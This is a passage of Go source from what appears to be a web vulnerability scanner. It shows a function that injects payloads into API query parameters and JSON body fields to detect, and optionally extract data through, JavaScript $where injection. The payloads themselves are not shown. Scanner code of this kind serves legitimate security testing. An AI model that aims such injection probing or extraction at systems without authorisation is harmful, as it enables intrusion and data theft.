// counterpart, mirroring blindsqli.TestAPIEndpoint's identical
// structure/reasoning exactly (including skipping a GET-method
// endpoint's query params as redundant with the normal crawl-and-test
// loop already reaching them via Test above).
func TestWhereInjectionAPIEndpoint(ctx context.Context, client *http.Client, baseURL string, ep apischema.Endpoint, extract bool, onAttempt func(string)) []Finding {
	fullURL, err := apischema.ResolveURL(baseURL, ep)
	if err != nil {
		return nil
	}
	method := strings.ToUpper(strings.TrimSpace(ep.Method))
	if method == "" || method == http.MethodGet {
		return nil
	}
	queryNames, bodyNames, baselineQuery, baselineBody := apischema.BaselineParams(ep)
	if len(queryNames) > whereJSMaxParamsPerURL {
		queryNames = queryNames[:whereJSMaxParamsPerURL]
	}
	if len(bodyNames) > whereJSMaxFieldsPerForm {
		bodyNames = bodyNames[:whereJSMaxFieldsPerForm]
	}
	if len(queryNames) == 0 && len(bodyNames) == 0 {
		return nil
	}

	newFetcher := func(kind, name string) whereJSFetcher {
		return func(ctx context.Context, payload string) (int, string, string, error) {
			u, err := url.Parse(fullURL)
			if err != nil {
				return 0, "", "", err
			}
			if len(baselineQuery) > 0 {
				vals := url.Values{}
				for k, v := range baselineQuery {
					vals.Set(k, v)
				}
				if kind == "query" {
					vals.Set(name, payload)
				}
				u.RawQuery = vals.Encode()
			}
			var bodyReader io.Reader
			if len(baselineBody) > 0 {
				fields := make(map[string]string, len(baselineBody))
				for k, v := range baselineBody {
					fields[k] = v
				}
				if kind == "body" {
					fields[name] = payload
				}
				raw, jerr := json.Marshal(fields)
				if jerr != nil {
					return 0, "", "", jerr
				}
				bodyReader = bytes.NewReader(raw)
			}
			return whereJSFetchHTTP(ctx, client, method, u.String(), bodyReader, "application/json")
		}
	}

	var out []Finding
	for _, name := range queryNames {
		if ctx.Err() != nil {
			break
		}
		if finding, ok := testWhereJSInjectionPoint(ctx, newFetcher("query", name), baselineQuery[name], "query parameter "+name, fullURL, extract, onAttempt); ok {
			out = append(out, finding)
		}
	}
	for _, name := range bodyNames {
		if ctx.Err() != nil {
			break
		}
		if finding, ok := testWhereJSInjectionPoint(ctx, newFetcher("body", name), baselineBody[name], "field "+name, fullURL, extract, onAttempt); ok {
			out = append(out, finding)
		}
	}
	return out
}
